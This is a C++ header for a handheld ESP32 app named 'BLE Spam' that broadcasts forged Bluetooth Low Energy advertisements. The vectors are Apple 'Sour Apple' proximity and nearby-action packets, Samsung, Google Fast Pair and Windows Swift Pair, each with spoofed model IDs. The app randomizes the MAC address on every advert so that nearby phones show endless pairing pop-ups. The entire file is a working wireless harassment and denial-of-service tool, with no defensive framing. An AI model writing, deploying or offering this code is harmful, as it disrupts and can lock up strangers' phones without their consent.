// =============================================================================
//  BleSpamApp.h  -  Fast BLE advertisement spam.
//     Vectors: Apple (Sour Apple), Samsung, Google Fast Pair, Windows, All.
//     Randomizes BOTH the payload and the BLE MAC address on every advert so
//     phones treat each as a brand-new device (no de-duplication) -> pop-ups.
// =============================================================================
#pragma once
#include "core/App.h"
#include "ui/UI.h"
#include <NimBLEDevice.h>
#include <esp_random.h>
extern "C" {
  #include "nimble/nimble/host/include/host/ble_hs.h"
}
#ifndef BLE_OWN_ADDR_RANDOM
#define BLE_OWN_ADDR_RANDOM 1
#endif

class BleSpamApp : public App {
public:
    BleSpamApp() { title = "BLE Spam"; }

    void onExit() override { if (_run) stop(); }

    App* tick(Btn b) override {
        switch (b) {
            case Btn::Back:   return BACK;
            case Btn::Next:   _mode = (_mode + 1) % MODES; markDirty(); return nullptr;
            case Btn::Alt:
            case Btn::Select: _run ? stop() : start(); markDirty(); return nullptr;
            default: break;
        }
        if (_run && (millis() - _last) >= 8) { _last = millis(); advertiseOnce(); }
        return nullptr;
    }

    void draw() override {
        const Palette& p = theme();
        UI::header("BLE Spam");
        M5.Display.fillRect(0, UI::bodyTop(), SCREEN_W, UI::bodyHeight(), p.bg);
        M5.Display.setTextDatum(middle_center);
        M5.Display.setFont(&fonts::Font0);
        M5.Display.setTextColor(p.textDim, p.bg);
        M5.Display.setTextSize(1);
        M5.Display.drawString("Target:", SCREEN_W/2, UI::bodyTop()+12);
        M5.Display.setTextColor(p.text, p.bg);
        M5.Display.setTextSize(2);
        M5.Display.drawString(MODE_NAME[_mode], SCREEN_W/2, UI::bodyTop()+34);
        M5.Display.setTextSize(1);
        if (_run) {
            M5.Display.setTextColor(p.text, p.bg);
            char s[32]; snprintf(s, sizeof(s), ">> %lu adv  ~%d/s",
                                 (unsigned long)_sent, _rate);
            M5.Display.drawString(s, SCREEN_W/2, UI::bodyTop()+60);
        } else {
            M5.Display.setTextColor(p.textDim, p.bg);
            M5.Display.drawString("idle", SCREEN_W/2, UI::bodyTop()+60);
        }
        UI::footer("Target", _run ? "Stop" : "Start", "Back");
    }

private:
    static constexpr int MODES = 5;
    static constexpr const char* MODE_NAME[MODES] =
        {"SourApple", "Samsung", "Google", "Windows", "All"};

    void start() {
        NimBLEDevice::init("");
        NimBLEDevice::setPower(ESP_PWR_LVL_P9);
        NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
        _adv = NimBLEDevice::getAdvertising();
        _adv->setMinInterval(0x20);
        _adv->setMaxInterval(0x20);
        _run = true; _sent = 0; _last = 0; _rateT = millis(); _rateC = 0; _rate = 0;
    }

    void stop() {
        if (_adv) _adv->stop();
        NimBLEDevice::deinit(true);
        _adv = nullptr; _run = false;
    }

    // New random "static" BLE address (two MSB = 11) for each advert.
    void newAddress() {
        uint8_t a[6];
        esp_fill_random(a, 6);
        a[5] |= 0xC0;
        ble_hs_id_set_rnd(a);
    }

    static void rnd(std::string& s, int from) {
        for (size_t i = from; i < s.size(); ++i) s[i] = (char)esp_random();
    }

    void advertiseOnce() {
        int m = _mode;
        if (m == 4) m = esp_random() % 4;        // "All" -> random vector

        NimBLEAdvertisementData ad;
        ad.setFlags(0x06);
        switch (m) {
            case 0: ad.setManufacturerData(appleProximity()); break;
            case 1: ad.setManufacturerData(samsung());        break;
            case 2: ad.setServiceData(NimBLEUUID((uint16_t)0xFE2C), googleFastPair());
                    break;
            case 3: ad.setManufacturerData(windowsSwift());   break;
        }

        _adv->stop();
        newAddress();                            // fresh MAC => no de-dup
        _adv->setAdvertisementData(ad);
        _adv->start();

        ++_sent; ++_rateC;
        uint32_t now = millis();
        if (now - _rateT >= 1000) { _rate = _rateC; _rateC = 0; _rateT = now; markDirty(); }
    }

    // ---- payload builders --------------------------------------------------
    std::string appleProximity() {
        static const uint16_t models[] = {0x0220,0x0e20,0x0a20,0x0f20,0x1320,
                                          0x1420,0x0320,0x0620,0x0b20,0x1120,
                                          0x1620,0x1720,0x1a20,0x1e20};
        static const uint8_t  actions[] = {0x27,0x09,0x13,0x20,0x19,0x1e,0x02,
                                           0x0b,0x01,0x06,0x0c,0x11};
        if (esp_random() & 1) {                       // proximity pairing (0x07)
            uint16_t md = models[esp_random() % (sizeof(models)/sizeof(*models))];
            std::string d(29, '\0');
            d[0]=0x4C; d[1]=0x00; d[2]=0x07; d[3]=0x19; d[4]=0x07;
            d[5]=(char)(md >> 8); d[6]=(char)(md & 0xFF); d[7]=0x55;
            rnd(d, 8);
            return d;
        } else {                                      // nearby action (0x0F)
            uint8_t act = actions[esp_random() % (sizeof(actions)/sizeof(*actions))];
            std::string d(23, '\0');
            d[0]=0x4C; d[1]=0x00; d[2]=0x0F; d[3]=0x05; d[4]=0xC1;
            d[5]=(char)act; d[6]=(char)esp_random(); d[7]=(char)esp_random();
            d[8]=(char)esp_random();
            d[9]=0x10; d[10]=0x05; d[11]=0x50; d[12]=(char)esp_random();
            rnd(d, 13);
            return d;
        }
    }

    std::string samsung() {
        static const uint8_t models[][2] =
            {{0x01,0x39},{0x01,0xa5},{0x05,0x57},{0x05,0x9b},{0x08,0x00},
             {0x0a,0x06},{0x0a,0x01},{0x0a,0x12}};
        const uint8_t* mm = models[esp_random() % (sizeof(models)/sizeof(*models))];
        std::string d(15, '\0');
        d[0]=0x75; d[1]=0x00; d[2]=0x42; d[3]=0x09; d[4]=0x81; d[5]=0x02;
        d[6]=0x14; d[7]=0x15; d[8]=0x03; d[9]=0x21; d[10]=0x01;
        d[11]=0x09; d[12]=mm[0]; d[13]=mm[1]; d[14]=(char)esp_random();
        return d;
    }

    std::string googleFastPair() {
        static const uint32_t ids[] =
            {0xCD8256,0x0000F0,0x02AA91,0x02D815,0x92BBBD,0x821F66,
             0x000006,0x00000A,0x0E30C3,0x02C95B};
        uint32_t id = ids[esp_random() % (sizeof(ids)/sizeof(*ids))];
        std::string d(6, '\0');
        d[0]=(char)((id >> 16) & 0xFF);
        d[1]=(char)((id >> 8)  & 0xFF);
        d[2]=(char)( id        & 0xFF);
        d[3]=0x00; d[4]=(char)esp_random(); d[5]=(char)esp_random();
        return d;
    }

    std::string windowsSwift() {
        std::string d(16, '\0');
        d[0]=0x06; d[1]=0x00; d[2]=0x03; d[3]=0x00; d[4]=0x80;
        rnd(d, 5);
        return d;
    }

    NimBLEAdvertising* _adv = nullptr;
    int      _mode = 0, _rate = 0, _rateC = 0;
    bool     _run  = false;
    uint32_t _sent = 0, _last = 0, _rateT = 0;
};
